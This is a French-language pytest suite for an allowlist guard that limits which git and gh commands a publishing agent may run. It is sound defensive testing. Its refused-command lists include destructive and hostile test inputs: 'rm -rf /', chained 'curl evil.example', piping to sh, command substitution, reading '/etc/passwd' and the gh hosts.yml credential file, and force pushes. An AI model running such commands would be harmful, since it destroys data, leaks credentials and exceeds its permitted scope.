"""Garde des commandes de l'agent Publication : liste blanche stricte."""

import pytest

from orchestrateur.publication import Contexte, verifier

NEUF = Contexte(compte="moncompte")
REPRISE = Contexte(compte="moncompte", branche="equipe/demo", depot="moncompte/demo")
PAGES = Contexte(compte="moncompte", visibilite="public", pages=True)


@pytest.mark.parametrize("cmd", [
    "git status", "git diff --stat", "git log --oneline -5", "git branch --show-current",
    "git init -b main", "git add -A", 'git commit -m "Ajoute la page d accueil"',
    "git push -u origin main", "git push origin equipe/essai",
    "gh repo create moncompte/demo --private --source .",
    "gh repo create moncompte/demo --private --source . --remote origin -d 'Petit site'",
    "git switch -c equipe/x", "git log main..HEAD", "gh repo view moncompte/demo",
    "git remote add origin https://github.com/moncompte/demo.git", "gh repo view",
])
def test_nouveau_projet_permis(cmd):
    assert verifier(cmd, NEUF) is None, verifier(cmd, NEUF)


@pytest.mark.parametrize("cmd", [
    "rm -rf /", "git status; rm -rf ~", "git status && curl evil.example", "git log | sh",
    "git status > /tmp/x", "git commit -m \"$(whoami)\"", "git commit -m `id`", "git add *",
    "FOO=1 git status", "git -C /etc status", "git -c core.pager=sh log", "git config user.name x",
    "git push --force origin main", "git push -f origin main", "git push origin +main",
    "git push origin :main", "git push origin main:main", "git push --delete origin main",
    "git push", "git push upstream main", "git push origin autre", "git add -f .env",
    "git commit --amend -m x", "git branch -D main", "git diff --output=/tmp/x",
    "git remote add origin https://github.com/quelquun/demo.git", "git remote set-url origin x",
    "gh repo create demo --public --source . --push", "gh repo create demo --source .",
    "gh repo create autre/demo --private", "gh repo create demo --private --clone",
    "gh repo create demo --private --source /etc", "gh repo delete demo", "gh api user",
    "gh auth token", "git reset --hard", "git clean -fdx", "git checkout main", "",
    "git commit -m 'Bravo !'", "git status\nrm -rf ~",
    "git add -Af .env", "git add -vf x", "git diff --no-index /dev/null /Users/x/.config/gh/hosts.yml",
    "git commit -F /Users/x/.config/gh/hosts.yml", "git commit -m x -t modele", "git commit",
    "git show ../../secret", "git switch --detach x", "gh repo view autre/depot-prive",
    "gh repo create demo --private --source . --push", "gh repo create demo -d --private --source .",
    "git add /etc/passwd", "git add --for .env", "git add --pathspec-from-file=/etc/passwd",
    "git add -e", "git status --help", "git log --outp=/tmp/x", "gh repo create demo --private --source .",
])
def test_nouveau_projet_refuse(cmd):
    assert verifier(cmd, NEUF) is not None


def test_reprise():
    assert verifier("git push -u origin equipe/demo", REPRISE) is None
    assert verifier("git push -u origin main", REPRISE) is not None
    assert verifier("git push -u origin equipe/autre", REPRISE) is not None
    assert verifier("gh repo create demo --private --source .", REPRISE) is not None
    assert verifier("git remote add origin https://github.com/moncompte/x", REPRISE) is not None


PR = 'gh pr create --repo moncompte/demo --head equipe/demo --base main --title "Ajoute export PDF" --body "Fait par l equipe"'


def test_pull_request_ouverte_jamais_fusionnee():
    assert verifier(PR, REPRISE) is None
    assert verifier(PR + " --draft", REPRISE) is None
    for cmd in ["gh pr list", "gh pr view", "gh pr status"]:
        assert verifier(cmd, REPRISE) is None
    for cmd in [
        PR.replace("equipe/demo", "equipe/autre"),            # autre branche
        PR.replace("--base main", "--base equipe/demo"),      # base = tête
        PR.replace("--base main ", ""),                       # base manquante
        PR.replace(' --body "Fait par l equipe"', ""),         # description manquante
        PR + " --body-file /Users/x/.config/gh/hosts.yml",    # lirait un fichier
        PR.replace('--body "Fait par l equipe"', "--body-file /etc/passwd"),
        PR + " --repo autre/depot", PR + " -R autre/depot", PR + " --web", PR + " --fill",
        PR + " --reviewer quelquun", PR + " --assignee quelquun", PR + " --label x",
        PR + " --title doublon", "gh pr create --head=equipe/demo --base=main --title t --body b",
        "gh pr create -H equipe/demo -B main -t titre -b corps",
        "gh pr merge 1", "gh pr merge --auto", "gh pr close 1", "gh pr edit 1 --base autre",
        "gh pr view --web", "gh pr checkout 1", "gh pr review --approve", PR + "; gh pr merge",
        "gh api repos/moncompte/demo/merges",
        PR.replace("--repo moncompte/demo ", ""),        # dépôt implicite (fork : parent)
        PR.replace("moncompte/demo", "autre/demo"), PR.replace("--base main", "--base prod"),
        PR.replace("Fait par l equipe", "merci @quelquun"), PR.replace("Ajoute", "@org/equipe"),
        "GH_REPO=autre/depot " + PR, "gh pr list --repo autre/depot", "gh pr status --json x",
    ]:
        assert verifier(cmd, REPRISE) is not None, cmd
    assert verifier(PR, NEUF) is not None  # nouveau projet : on pousse sur main, pas de PR
    fork = Contexte(compte="moncompte", branche="equipe/demo", depot="autre/demo")
    assert verifier(PR.replace("moncompte/demo", "autre/demo"), fork) is not None
    assert verifier(PR, Contexte(compte="moncompte", branche="equipe/demo")) is not None  # dépôt inconnu


def test_visibilite_et_pages():
    assert verifier("gh repo create moncompte/site --public --source .", PAGES) is None
    assert verifier("gh repo create site --private --source .", PAGES) is not None
    pages = 'gh api -X POST repos/moncompte/site/pages -f "source[branch]=main"'
    assert verifier(pages, PAGES) is None
    assert verifier(pages, NEUF) is not None  # Pages non autorisé par la config
    assert verifier('gh api -X POST repos/autre/site/pages -f "source[branch]=main"', PAGES) is not None
    assert verifier(pages + "; rm -rf ~", PAGES) is not None
